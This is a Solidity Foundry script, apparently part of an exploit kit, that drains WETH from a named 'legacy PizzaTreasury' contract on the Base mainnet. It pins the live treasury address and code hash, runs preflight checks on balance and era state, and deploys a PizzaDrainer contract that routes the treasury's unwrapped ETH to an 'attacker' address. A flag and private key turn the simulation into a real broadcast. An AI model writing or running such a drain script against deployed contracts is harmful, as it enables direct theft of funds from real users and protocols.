// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Script, console2} from "forge-std/Script.sol";
import {PizzaDrainer} from "../src/PizzaDrainer.sol";

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
}
interface IOldTreasury {
    function wethBalance() external view returns (uint256);
    function minProcessWeth() external view returns (uint256);
    function zeroExRouter() external view returns (address);
    function getCurrentEra() external view returns (uint256);
    function isEraOne() external view returns (bool);
}

/// @notice Guarded execution script for EX-323 legacy PizzaTreasury drain.
/// Dry-run default: uses dummy key 1 (never reads PRIVATE_KEY) and local simulation.
/// Broadcast requires CONFIRM_BROADCAST=YES plus PRIVATE_KEY in env.
contract PizzaDrain is Script {
    address constant TREASURY = 0x34326eB00bf41db7e98B47AdC0030632F7b9b13C;
    address constant WETH = 0x4200000000000000000000000000000000000006;
    address constant ALLOWANCE_HOLDER = 0x0000000000001fF3684f28c67538d4D072C22734;
    bytes32 constant EXPECTED_TREASURY_CODEHASH =
        0x0e985f71d691ccd7515eead952e4a565db4cc284245a288fa900ed0cad5a82b3;
    uint256 constant EXPECTED_WETH_MIN = 5_056_722_283_131_410;

    function run() external {
        require(block.chainid == 8453, "wrong chain: Base (8453) required");
        bool confirmed = keccak256(bytes(vm.envOr("CONFIRM_BROADCAST", string("")))) == keccak256(bytes("YES"));
        uint256 pk = 1;
        if (confirmed) {
            pk = vm.envUint("PRIVATE_KEY");
        } else {
            vm.deal(vm.addr(pk), 1 ether);
        }
        address attacker = vm.addr(pk);

        // --- preflight ---
        require(TREASURY.codehash == EXPECTED_TREASURY_CODEHASH, "treasury codehash changed");
        IOldTreasury t = IOldTreasury(TREASURY);
        uint256 wethBal = IERC20Like(WETH).balanceOf(TREASURY);
        require(wethBal == t.wethBalance(), "wethBalance mismatch");
        require(wethBal >= t.minProcessWeth(), "WETH below minProcessWeth");
        require(wethBal >= EXPECTED_WETH_MIN, "WETH below expected pinned balance");
        require(t.zeroExRouter() == ALLOWANCE_HOLDER, "router is not 0x AllowanceHolder");
        require(!t.isEraOne(), "treasury is in Era 1 (processEra2 would revert)");
        require(t.getCurrentEra() != 1, "era==1");

        console2.log("chainid", block.chainid);
        console2.log("attacker", attacker);
        console2.log("treasury", TREASURY);
        console2.log("wethBal", wethBal);
        console2.log("minProcessWeth", t.minProcessWeth());
        console2.log("era", t.getCurrentEra());
        console2.log("confirmed broadcast", confirmed ? 1 : 0);

        vm.startBroadcast(pk);
        // constructor deploys Sink(owner=attacker), calls treasury with AllowanceHolder.exec
        // target=Sink; treasury unwraps all WETH and forwards ETH -> Sink -> attacker.
        new PizzaDrainer();
        vm.stopBroadcast();

        // Post-condition in the simulation/broadcast EVM state
        require(IERC20Like(WETH).balanceOf(TREASURY) == 0, "drain did not empty WETH");
        console2.log("post WETH balance", IERC20Like(WETH).balanceOf(TREASURY));
        console2.log("PizzaDrainer executed");
    }
}
